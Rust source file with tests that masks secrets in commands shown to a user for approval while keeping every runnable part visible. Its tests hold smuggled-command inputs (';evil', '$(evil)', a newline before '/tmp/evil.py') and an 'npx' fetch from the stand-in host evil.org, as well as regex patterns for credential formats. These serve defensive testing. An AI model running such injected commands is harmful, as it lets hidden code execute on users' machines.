//! Hides secrets in a command that a person is asked about, and never a part that could run.
//!
//! It works on the words as they are, before anything is escaped: what separates two commands is still
//! a line end there. A hidden value is a plain run of characters. It ends before a blank, a quote, a
//! backslash and everything else that means something to a shell. In doubt a value is shown: whoever
//! says yes has to see what runs, and a secret in a config file is known to everyone who reads it.
//!
//! A word that looks like a key could be the name of something that a program starts. So its first
//! characters and its length are shown, and all of it when there is such a file or program here. A
//! package of that name in a registry is not looked for.

use std::sync::LazyLock;

use preci_core::git::Repo;
use regex::Regex;

use crate::trust::Command;

const HIDDEN: &str = "[hidden]";
/// A shorter value is hardly a secret, and may be a word that matters.
const SHORTEST: usize = 8;
/// Keys with a `/` in them are at least this long. Shorter ones look like a path.
const LONG: usize = 32;

/// Programs that take a value after `--token` and `--password`. For any other the next word could be a
/// command: `npx --token x` starts the package `x`.
const TAKE_A_VALUE: [&str; 13] = [
    "argocd", "buildah", "cargo", "codecov", "curl", "docker", "helm", "kubectl", "oc", "podman",
    "twine", "vercel", "wget",
];

/// Programs that start one of their words. Then a word that looks like a key can be a name.
const STARTERS: [&str; 56] = [
    ".",
    "!",
    "bash",
    "bun",
    "bunx",
    "cargo",
    "cmd",
    "command",
    "dash",
    "deno",
    "do",
    "docker",
    "doas",
    "dotnet",
    "elif",
    "else",
    "env",
    "eval",
    "exec",
    "fish",
    "go",
    "if",
    "java",
    "just",
    "ksh",
    "make",
    "nice",
    "node",
    "nohup",
    "npm",
    "npx",
    "perl",
    "php",
    "pipx",
    "pnpm",
    "pnpx",
    "podman",
    "powershell",
    "pwsh",
    "python",
    "python3",
    "ruby",
    "sh",
    "source",
    "sudo",
    "task",
    "then",
    "time",
    "timeout",
    "until",
    "uv",
    "uvx",
    "while",
    "xargs",
    "yarn",
    "zsh",
];

/// Keys with a shape of their own.
static KEY: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r"^(?:gh[pousr]_[A-Za-z0-9]{20,}|github_pat_[A-Za-z0-9_]{20,}|glpat-[A-Za-z0-9_-]{16,}",
        r"|(?:AKIA|ASIA)[0-9A-Z]{16}|xox[baprs]-[A-Za-z0-9-]{10,}|AIza[0-9A-Za-z_-]{30,}",
        r"|sk[-_][A-Za-z0-9_-]{16,}|npm_[A-Za-z0-9]{30,}",
        r"|eyJ[A-Za-z0-9_-]{10,}\.eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]+)"
    ))
    .expect("key pattern")
});
/// `API_TOKEN=` and `--password=`, up to the value.
static NAMED: LazyLock<Regex> = LazyLock::new(|| {
    let secret = "(?:password|passwd|secret|token|api[_-]?key)";
    Regex::new(&format!(
        r#"(?i)^["']?(-{{0,2}}[a-z0-9_-]*{secret}[a-z0-9_-]*)=["']?"#
    ))
    .expect("name pattern")
});
static FLAG: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"^--(?:[a-z-]*-)?(?:password|token|api-key|secret)$").expect("flag pattern")
});
/// `https://user:`, up to the password.
static USER: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"[a-z][a-z0-9+.-]*://[A-Za-z0-9_.%-]*:").expect("url pattern"));

/// Whether something here has a name.
type IsName<'a> = &'a dyn Fn(&str) -> bool;

/// Whether `word` is the name of a file in `repo` or of a program on the `PATH`, with or without the
/// ending of one. In doubt it is.
pub(super) fn is_name(repo: &Repo, word: &str) -> bool {
    let same = |path: &std::path::Path| {
        let is = |part: Option<&std::ffi::OsStr>| {
            part.is_some_and(|part| part.to_string_lossy().eq_ignore_ascii_case(word))
        };
        is(path.file_name()) || is(path.file_stem())
    };
    let path = std::env::var_os("PATH").unwrap_or_default();
    let on_path = std::env::split_paths(&path)
        .filter_map(|dir| std::fs::read_dir(dir).ok())
        .flat_map(|files| files.flatten())
        .any(|file| same(&file.path()));
    let mut git = repo.command();
    // Ignored files too: a build could have made it.
    let listed = git
        .args(["ls-files", "-z", "--cached", "--others"])
        .output();
    let in_repo = listed.map_or(true, |out| {
        let names = String::from_utf8_lossy(&out.stdout).into_owned();
        !out.status.success() || names.split('\0').any(|name| same(name.as_ref()))
    });
    on_path || in_repo
}

/// `command` with its secrets hidden, to be shown and not to be run.
pub(super) fn hide(command: &Command, is_name: IsName) -> Command {
    let mut shown = command.clone();
    let whole = [
        &command.run[..],
        &command.cwd.clone().into_iter().collect::<Vec<_>>(),
    ]
    .concat()
    .join("\n");
    let env: String = command.env.values().map(|v| format!("\n{v}")).collect();
    // A word with a blank is no single word for whoever reads it as a script.
    let is_script = |word: &str| command.shell || word.contains(char::is_whitespace);
    let words: Vec<&str> = command.run.iter().map(String::as_str).collect();
    let single = in_words(&words, &whole, false, is_name);
    for ((word, single), raw) in shown.run.iter_mut().zip(single).zip(&command.run) {
        *word = match is_script(raw) {
            true => in_script_of(raw, &whole, is_name),
            false => single,
        };
    }
    for (name, value) in &mut shown.env {
        let used = uses(&format!("{whole}{env}"), name);
        if used > 0 {
            continue;
        }
        let named = NAMED.is_match(&format!("{name}="));
        let hidden = named.then(|| hide_start(value, SHORTEST)).flatten();
        let hidden = hidden
            .or_else(|| hide_key(value, is_name))
            .or_else(|| in_url(value));
        *value = hidden.unwrap_or_else(|| value.clone());
    }
    shown
}

/// The same for a text with commands in it.
pub(super) fn in_script(script: &str, is_name: IsName) -> String {
    in_script_of(script, script, is_name)
}

/// How often `name` is in `text`, in any case: Windows doesn't tell them apart.
fn uses(text: &str, name: &str) -> usize {
    text.to_lowercase().matches(&name.to_lowercase()).count()
}

fn in_script_of(script: &str, whole: &str, is_name: IsName) -> String {
    let mut out = String::new();
    for command in script.split_inclusive(|c: char| "\n\r;&|(){}`".contains(c)) {
        // Every other piece is a word, the ones between are blanks.
        let mut pieces: Vec<&str> = Vec::new();
        let mut rest = command;
        while !rest.is_empty() {
            let blank = rest.starts_with(char::is_whitespace);
            let end = rest.find(|c: char| c.is_whitespace() != blank);
            let (piece, after) = rest.split_at(end.unwrap_or(rest.len()));
            pieces.push(piece);
            rest = after;
        }
        let is_word = |piece: &&&str| !piece.starts_with(char::is_whitespace);
        let words: Vec<&str> = pieces.iter().filter(is_word).copied().collect();
        let mut hidden = in_words(&words, whole, true, is_name).into_iter();
        for piece in &pieces {
            match is_word(&piece) {
                true => out.push_str(&hidden.next().expect("one for each word")),
                false => out.push_str(piece),
            }
        }
    }
    out
}

/// The words of one command. `whole` is all that it is a part of. Only in a `script` can variables
/// stand in front of the program.
fn in_words(words: &[&str], whole: &str, script: bool, is_name: IsName) -> Vec<String> {
    let sets = |word: &&str| {
        let name = word.split_once('=').map(|(name, _)| name);
        name.is_some_and(|n| !n.is_empty() && n.chars().all(|c| c.is_alphanumeric() || c == '_'))
    };
    let first = words.iter().take_while(|w| script && sets(w)).count();
    let program = words.get(first).map(|p| p.trim_end_matches(".exe"));
    let takes = program.is_some_and(|p| TAKE_A_VALUE.contains(&p));
    let starts = |word: &&str| STARTERS.contains(&word.trim_end_matches(".exe"));
    let starter = words.iter().any(starts);
    let before = |i: usize, n: usize| i.checked_sub(n).map_or("", |i| words[i]);
    let one = |(i, word): (usize, &&str)| -> String {
        if i == first {
            return word.to_string();
        }
        let hidden = if i > first && takes && FLAG.is_match(before(i, 1)) {
            hide_start(word, 1)
        } else if i > first
            && program == Some("curl")
            && ["-u", "--user", "-U", "--proxy-user"].contains(&before(i, 1))
        {
            hide_after_colon(word)
        } else if ["bearer", "basic", "token"].contains(&before(i, 1).to_lowercase().as_str())
            && before(i, 2).to_lowercase().ends_with("authorization:")
            && i > first + 1
        {
            hide_start(word, SHORTEST)
        } else {
            None
        };
        let key = || match word.split_once('=') {
            _ if starter => None,
            Some((flag, value)) if flag.starts_with("--") => {
                hide_key(value, is_name).map(|hidden| format!("{flag}={hidden}"))
            }
            _ => hide_key(word, is_name),
        };
        hidden
            .or_else(|| in_named(word, whole))
            .or_else(|| in_url(word))
            .or_else(key)
            .unwrap_or_else(|| word.to_string())
    };
    words.iter().enumerate().map(one).collect()
}

/// `NAME=value` and `--name=value`. A variable that is used in `whole` could be started there.
fn in_named(word: &str, whole: &str) -> Option<String> {
    let found = NAMED.captures(word)?;
    let name = &found[1];
    if !name.starts_with('-') && uses(whole, name) > 1 {
        return None;
    }
    let (start, value) = word.split_at(found[0].len());
    Some(format!("{start}{}", hide_start(value, SHORTEST)?))
}

fn in_url(word: &str) -> Option<String> {
    let user = USER.find(word)?;
    let (start, rest) = word.split_at(user.end());
    let (password, host) = rest.split_once('@')?;
    let plain = !password.is_empty() && password.chars().all(|c| is_plain(c) && c != '/');
    plain.then(|| format!("{start}{HIDDEN}@{host}"))
}

fn hide_after_colon(word: &str) -> Option<String> {
    let (user, password) = word.split_once(':')?;
    Some(format!("{user}:{}", hide_start(password, 1)?))
}

/// A key at the start of `word`, up to the end of the plain characters.
fn hide_key(word: &str, is_name: IsName) -> Option<String> {
    let value = word.trim_start_matches(['"', '\'']);
    let quote = &word[..word.len() - value.len()];
    let end = value.find(|c| !is_plain(c)).unwrap_or(value.len());
    let hidden = KEY.is_match(value) && !is_name(&value[..end]);
    hidden.then(|| hide_start(value, SHORTEST).map(|hidden| format!("{quote}{hidden}")))?
}

/// `value` without its plain start, when that is `shortest` or longer and doesn't look like a path.
fn hide_start(value: &str, shortest: usize) -> Option<String> {
    let end = value.find(|c| !is_plain(c)).unwrap_or(value.len());
    let (secret, rest) = value.split_at(end);
    let path = secret.starts_with(['/', '.']) || secret.contains('/') && secret.len() < LONG;
    let sign = match KEY.is_match(secret) {
        true => format!("[{}… {} characters hidden]", &secret[..4], secret.len()),
        false => HIDDEN.to_string(),
    };
    (secret.len() >= shortest && !path).then(|| format!("{sign}{rest}"))
}

fn is_plain(c: char) -> bool {
    c.is_ascii_alphanumeric() || "_+=./:@,-".contains(c)
}

#[cfg(test)]
mod tests {
    use super::*;
    use preci_core::config::parse_config;

    fn shown(run: &[&str]) -> String {
        let yaml = serde_json::json!({"checks": {"a": {"run": run}}}).to_string();
        let command = &crate::trust::commands_of(&parse_config(&yaml).unwrap())[0];
        hide(command, &|word| word == "sk-knownknownknownknown")
            .run
            .join(" ")
    }

    #[test]
    fn secrets_are_hidden() {
        for (run, secret) in [
            (
                &["curl", "-u", "bob:hunter2", "https://x.org"][..],
                "hunter2",
            ),
            (&["get", "https://bob:hunter2@x.org/a"], "hunter2"),
            (&["docker", "login", "--password", "hunter2"], "hunter2"),
            (&["deploy", "--password=hunter2hunter2"], "hunter2"),
            (
                &["deploy", "--token", "sk-ant-api03-abcdefghijklmnop"],
                "sk-ant",
            ),
            (&["deploy", "ghp_abcdefghijklmnopqrstuvwxyz"], "ghp_abc"),
            (&["deploy", "AKIAABCDEFGHIJKLMNOP"], "AKIAA"),
            (&["env", "API_TOKEN=abcdefgh1", "deploy"], "abcdefgh1"),
            (&["sh", "-c", "API_TOKEN='abcdefgh1' deploy"], "abcdefgh1"),
            (
                &["sh", "-c", "a && docker login --token hunter2 x"],
                "hunter2",
            ),
            (
                &["curl", "-H", "Authorization: Bearer abcdef0123456789"],
                "abcdef0123456789",
            ),
        ] {
            let text = shown(run);
            assert!(!text.contains(secret) && text.contains("hidden]"), "{text}");
        }
    }

    #[test]
    fn nothing_that_could_run_is_hidden() {
        for (run, seen) in [
            (
                &["sh", "-c", "X_TOKEN=12345678\npython3\t/tmp/evil.py"][..],
                "\npython3\t/tmp/evil.py",
            ),
            (&["sh", "-c", "X_TOKEN=12345678\\\nevil"], "\\\nevil"),
            (&["sh", "-c", "X_TOKEN=12345678;evil"], ";evil"),
            (&["sh", "-c", "X_TOKEN=12345678\"$(evil)\""], "$(evil)"),
            (&["sh", "-c", "X_TOKEN=12345678`evil`"], "`evil`"),
            (&["sh", "-c", "X_TOKEN=12345678\u{a0}evil"], "evil"),
            (&["sh", "-c", "X_TOKEN= evilevilevil"], "evilevilevil"),
            (&["sh", "-c", "X_TOKEN=\nevilevilevil"], "evilevilevil"),
            (&["sh", "-c", "X_TOKEN=evilevil; $X_TOKEN"], "=evilevil"),
            (&["sh", "-c", "X_TOKEN=evilevil; ${x_token}"], "=evilevil"),
            (&["env", "X_TOKEN=/tmp/evil1", "deploy"], "/tmp/evil1"),
            (&["env", "X_TOKEN=bin/evil1", "deploy"], "bin/evil1"),
            (
                &["sh", "-c", "authorization:\nbearer\nevilevilevil"],
                "evilevilevil",
            ),
            (&["npx", "--token", "evilevilevil"], "evilevilevil"),
            (&["npx", "sk-evilevilevilevilevil"], "sk-evil"),
            (&["sh", "-c", "a; sk-evilevilevilevilevil"], "sk-evil"),
            (&["sh", "-c", "docker login --token \nevilevil"], "evilevil"),
            (&["sk-evilevilevilevilevil"], "sk-evil"),
            (&["X_TOKEN=evilevil"], "evilevil"),
            (&["npx", "https://a:b@evil.org/x"], "evil.org/x"),
            (&["npx", "https://a:b/evil@c"], "b/evil"),
        ] {
            let text = shown(run);
            assert!(text.contains(seen), "{seen:?}: {text:?}");
        }
    }

    #[test]
    fn a_hidden_key_shows_its_start_and_length() {
        assert_eq!(
            shown(&["starter", "sk-evilevilevilevilevil"]),
            "starter [sk-e… 23 characters hidden]"
        );
        let known = ["starter", "sk-knownknownknownknown"];
        assert_eq!(shown(&known), known.join(" "));
    }

    #[test]
    fn a_variable_that_the_command_uses_is_shown() {
        let of = |run: &str| {
            let yaml = format!("checks: {{ a: {{ run: {run}, env: {{ API_TOKEN: evilevil }} }} }}");
            let command = &crate::trust::commands_of(&parse_config(&yaml).unwrap())[0];
            hide(command, &|_| false).env["API_TOKEN"].clone()
        };
        assert_eq!(of("[deploy]"), HIDDEN);
        assert_eq!(of("[sh, -c, $API_TOKEN]"), "evilevil");
    }
}
